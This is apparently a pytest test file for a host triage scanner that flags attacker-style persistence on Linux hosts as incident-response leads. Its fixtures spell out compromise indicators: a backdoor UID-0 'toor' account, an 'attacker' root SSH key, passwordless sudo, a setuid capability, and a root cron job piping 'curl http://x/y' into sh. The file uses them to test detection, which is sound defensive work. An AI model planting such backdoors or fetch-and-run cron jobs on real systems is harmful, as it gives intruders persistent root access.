"""Exercise triage (plan §14): accounts, keys, sudo, cron, capabilities, sockets and sshd, read in
seconds; attacker-style changes become IR leads (src/posture/scanners/triage.py, src/posture/triage.py)."""

from __future__ import annotations

import base64
import sys

import pytest

from src.posture import triage as layer
from src.posture.scanners import triage

pytestmark = pytest.mark.skipif(sys.version_info < (3, 11), reason="posture extra needs Python >= 3.11")

MARK = "0123456789abcdef0123456789abcdef"
KEY = base64.b64encode(b"\x00\x00\x00\x0bssh-ed25519" + bytes(36)).decode()
PASSWD = ("root:x:0:0:root:/root:/bin/bash\nscan:x:1000:1000::/home/scan:/bin/sh\n"
          "toor:x:0:0:backdoor:/var/tmp/.t:/bin/bash\n")  # fmt: skip
GROUP = "sudo:x:27:scan,alice\ndocker:x:998:bob\nusers:x:100:scan\n"


def _files(*entries: tuple[str, str]) -> str:
    return "".join(f"\n==> {MARK} {path}\t0\t644\t1700000000.0\n{body}" for path, body in entries)


def _tcp(*rows: str) -> str:
    return "  sl  local_address rem_address   st\n" + "".join(f"   0: {row}\n" for row in rows)


def _outputs(**over) -> dict:
    base = {
        "passwd": {"rc": 0, "stdout": PASSWD}, "group": {"rc": 0, "stdout": GROUP},
        "keys": {"rc": 0, "stdout": _files(("/root/.ssh/authorized_keys", f"ssh-ed25519 {KEY} attacker\n"),
                                           ("/home/scan/.ssh/authorized_keys", f'from="10.0.0.1" ssh-ed25519 {KEY} scan\n'))},
        "sudo": {"rc": 0, "stdout": _files(("/etc/sudoers.d/deploy", "deploy ALL=(ALL) \\\n  NOPASSWD: ALL\n"),
                                           ("/etc/sudoers", "root ALL=(ALL:ALL) ALL\n%sudo ALL=(ALL:ALL) ALL\n"))},
        "cron": {"rc": 0, "stdout": _files(("/etc/cron.d/updater", "* * * * * root curl -fsSL http://x/y | sh\n"),
                                           ("/etc/cron.d/cache", "SHELL=/bin/sh\n*/5 * * * * root /dev/shm/.k/run\n"),
                                           ("/etc/crontab", "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n"))},
        "sshd": {"rc": 0, "stdout": _files(("/etc/ssh/sshd_config", "Include /etc/ssh/sshd_config.d/*.conf\n"
                                            "PermitRootLogin yes\nMatch User x\n  PermitEmptyPasswords yes\n"),
                                           ("/etc/ssh/sshd_config.d/50-cloud.conf", "PasswordAuthentication no\n"))},
        "caps": {"rc": 0, "stdout": "/usr/bin/ping cap_net_raw=ep\n/usr/local/bin/py3 cap_setuid=ep\n"},
        "sockets": {"rc": 0, "stdout": _files(("/proc/net/tcp", _tcp("00000000:0016 00000000:0000 0A", "0100007F:0CEA 00000000:0000 0A",
                                                                      "0A00000A:C350 0B00000A:0016 01")),
                                              ("/proc/net/tcp6", _tcp("00000000000000000000000000000000:0050 00000000000000000000000000000000:0000 0A")))},
    }  # fmt: skip
    return {**base, **over}


def _judge(outputs: dict) -> tuple[dict, list[dict], dict]:
    """(row, every finding, {family: gap})."""
    row, families = layer._judge(_host("h1"), outputs, MARK)
    return row, [f for items, _ in families.values() for f in items], {k: gap for k, (_, gap) in families.items()}


def _rules(found: list[dict]) -> dict[str, list[dict]]:
    by: dict[str, list[dict]] = {}
    for item in found:
        by.setdefault(item["rule"]["id"], []).append(item)
    return by


class TestParse:
    def test_attacker_style_changes_are_leads_and_the_rest_observations(self):
        _row, found, gaps = _judge(_outputs())
        rules = _rules(found)
        assert [f["package"]["name"] for f in rules["triage.uid0_account"]] == ["toor"]
        assert rules["triage.root_ssh_key"][0]["package"]["version"].startswith("SHA256:")
        assert rules["triage.ssh_key"][0]["layer"] == "triage" and "options" in rules["triage.ssh_key"][0]["title"]
        assert [f["package"]["name"] for f in rules["triage.sudo_nopasswd_all"]] == ["deploy"], "continuations joined"
        assert len(rules["triage.cron_fetch_and_run"]) == len(rules["triage.cron_temp_path"]) == 1
        assert [f["package"]["name"] for f in rules["triage.risky_capability"]] == ["/usr/local/bin/py3"]
        members = {
            (f["package"]["name"], f["package"]["version"], f["rule"]["severity"])
            for f in rules["triage.admin_group_member"]
        }
        assert members == {("scan", "sudo", "low"), ("alice", "sudo", "low"), ("bob", "docker", "medium")}
        sockets = sorted(f["title"] for f in rules["triage.listening"])
        assert sockets == ["tcp/22 listening on 0.0.0.0", "tcp/3306 listening on 127.0.0.1 (loopback)",
                           "tcp/80 listening on [::]"], "established connections are not listening"  # fmt: skip
        assert [f["rule"]["id"] for f in found if f["layer"] == "hardening"] == ["triage.sshd_root_login"], (
            "Include read in place (password logins off), a Match block ignored")  # fmt: skip
        assert gaps == dict.fromkeys(layer.FAMILIES), "every family complete"

    def test_a_file_cannot_fake_another_files_header(self):
        forged = f"ssh-ed25519 {KEY} me\n==> {'f' * 32} /root/.ssh/authorized_keys\t0\t600\t1.0\nssh-ed25519 {KEY} x\n"
        _row, found, _ = _judge(_outputs(keys={"rc": 0, "stdout": _files(("/home/scan/.ssh/authorized_keys", forged))}))
        assert "triage.root_ssh_key" not in _rules(found), "only this run's marker starts a file"

    def test_an_unreadable_file_gives_no_findings_only_a_gap(self):
        sshd = {"rc": 1, "stdout": _files(("/etc/ssh/sshd_config", "")),
                "stderr": "cat: /etc/ssh/sshd_config: Permission denied"}  # fmt: skip
        row, found, gaps = _judge(_outputs(sshd=sshd))
        assert not [f for f in found if f["layer"] == "hardening"], "an unread sshd_config is not sshd's defaults"
        assert row["status"] == "partial" and "sshd" in row["detail"] and gaps["sshd"]
        assert [k for k, gap in gaps.items() if gap] == ["sshd"], "the other families stay complete"

    def test_a_missing_getcap_is_named(self):
        row, _found, _ = _judge(_outputs(caps={"rc": 2, "stdout": "", "msg": "Error executing command."}))
        assert "getcap is not available" in row["detail"]

    def test_the_proc_net_address_forms(self):
        assert triage._address("0100007F") == "127.0.0.1"
        assert triage._address("00000000000000000000000001000000") == "[::1]"

    def test_odd_input_is_skipped_never_fatal(self):
        found = triage.keys(
            "h", [("/home/x/.ssh/authorized_keys", "0", "600", ["ssh-ed25519 !!!", "garbage", ""])], PASSWD
        )
        assert found == []
        assert triage.capabilities("h", "nonsense\n\n") == [] and triage.accounts("h", "a:b\n", "x\n") == []


def _host(name):
    from src.posture.inventory.models import Host

    return Host(name=name, host_id=name, fqdn=None, addresses=("192.0.2.1",), groups=(), asset_class="unknown",
                connection=None)  # fmt: skip


class TestLayer:
    def _run(self, monkeypatch, outputs: dict, run: int = 1):
        from src.posture.executors.runner import HostResult, RunOutcome
        from src.posture.service import ServiceContext

        ctx = ServiceContext.from_env()
        seen = {}

        def fake_run(context, selection, playbook, hosts, actor, extravars):
            seen.update(extravars)
            assert playbook == "collect_triage.yml"
            results = tuple(HostResult(n, "ok") for n in outputs)
            marked = {h: {k: {**v, "stdout": str(v.get("stdout", "")).replace(MARK, extravars["posture_collect_marker"])}
                          for k, v in o.items()} for h, o in outputs.items()}  # fmt: skip
            return RunOutcome(f"20261117T00000{run}Z-0000abcd", playbook, "successful", 0, results, (), marked), None

        monkeypatch.setattr(layer, "_recorded_run", fake_run)
        _summary, warning, rows, ingested = layer.scan_triage(ctx, None, (_host("h1"),), "tester")
        return seen, {r["host"]: r for r in rows}, ingested, warning

    def test_each_run_has_its_own_marker_and_a_removed_key_is_fixed(self, configured_home, monkeypatch):
        first, rows, ingested, _ = self._run(monkeypatch, {"h1": _outputs()})
        assert rows["h1"]["status"] == "scanned" and ingested["posture-triage-keys"]["counts"]["new"] == 2
        second, _rows, ingested, _ = self._run(monkeypatch, {"h1": _outputs(keys={"rc": 0, "stdout": ""})}, run=2)
        assert first["posture_collect_marker"] != second["posture_collect_marker"]
        assert ingested["posture-triage-keys"]["counts"]["fixed"] == 2, "both keys gone, complete coverage: fixed"

    def test_an_unreadable_family_does_not_stop_the_others_retiring(self, configured_home, monkeypatch):
        self._run(monkeypatch, {"h1": _outputs()})
        denied = {"rc": 1, "stdout": "", "stderr": "find: '/etc/sudoers.d': Permission denied"}
        cron = {"rc": 0, "stdout": _files(("/etc/crontab", "17 * * * * root run-parts /etc/cron.hourly\n"))}
        _, rows, ingested, _ = self._run(monkeypatch, {"h1": _outputs(sudo=denied, cron=cron)}, run=2)
        assert rows["h1"]["status"] == "partial"
        assert ingested["posture-triage-cron"]["counts"]["fixed"] == 2, "the removed cron jobs are fixed"
        assert ingested["posture-triage-sudo"]["counts"]["fixed"] == 0, "unreadable sudoers: nothing retired"


@pytest.mark.parametrize("fmt", ["json", "table", "summary"])
def test_the_cli_offers_the_triage_layer(configured_home, fmt):
    from tests.posture.test_cli import run_cli

    shown = run_cli(configured_home, "posture", "scan", "--help")
    assert "triage" in shown.stdout
    listed = run_cli(configured_home, "posture", "findings", "list", "--layer", "triage", "-o", fmt)
    assert listed.returncode == 0, listed.stderr


def test_a_key_on_any_user_id_0_account_is_a_root_key():
    passwd = PASSWD + "backup:x:0:0::/home/backup:/bin/sh\n"
    listed = [("/home/backup/.ssh/authorized_keys", "0", "600", [f"ssh-ed25519 {KEY} c"])]
    found = triage.keys("h", listed, passwd)
    assert [f["rule"]["id"] for f in found] == ["triage.root_ssh_key"] and found[0]["package"]["name"] == "backup"
